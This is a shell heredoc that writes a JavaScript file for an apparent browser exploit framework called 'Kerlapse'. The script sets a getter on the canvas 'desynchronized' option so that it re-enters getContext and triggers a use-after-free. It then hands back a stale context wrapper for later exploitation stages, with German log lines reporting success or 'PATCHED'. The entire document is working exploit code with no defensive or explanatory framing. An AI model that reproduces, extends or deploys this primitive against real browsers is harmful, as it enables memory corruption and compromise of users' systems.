cat << 'EOF' > /mnt/kerlapse/js/primitive.js
window.KerlapsePrimitive = {
    trigger: async function() {
        window.addLog('info', '[Primitive] Starte Canvas UAF (desynchronized)...');
        let canvas = document.createElement('canvas');
        canvas.width = 1; canvas.height = 1;
        document.body.appendChild(canvas);

        let inner = null;
        let getterFired = 0;
        let opts = {};

        Object.defineProperty(opts, 'desynchronized', {
            get: function () {
                getterFired++;
                if (getterFired === 1) { inner = canvas.getContext('2d'); }
                return false;
            },
            enumerable: true
        });

        let outer = null;
        try { outer = canvas.getContext('2d', opts); } catch (e) { window.addLog('error', 'Threw: ' + e); return null; }

        if (!inner || outer === inner) {
            window.addLog('error', '[Primitive] UAF fehlgeschlagen (PATCHED).');
            return null;
        }
        window.addLog('info', '[Primitive] UAF erfolgreich.');
        await window.KerlapseUtils.sleep(150); 
        return { staleWrapper: inner, canvas: canvas };
    }
};
EOF
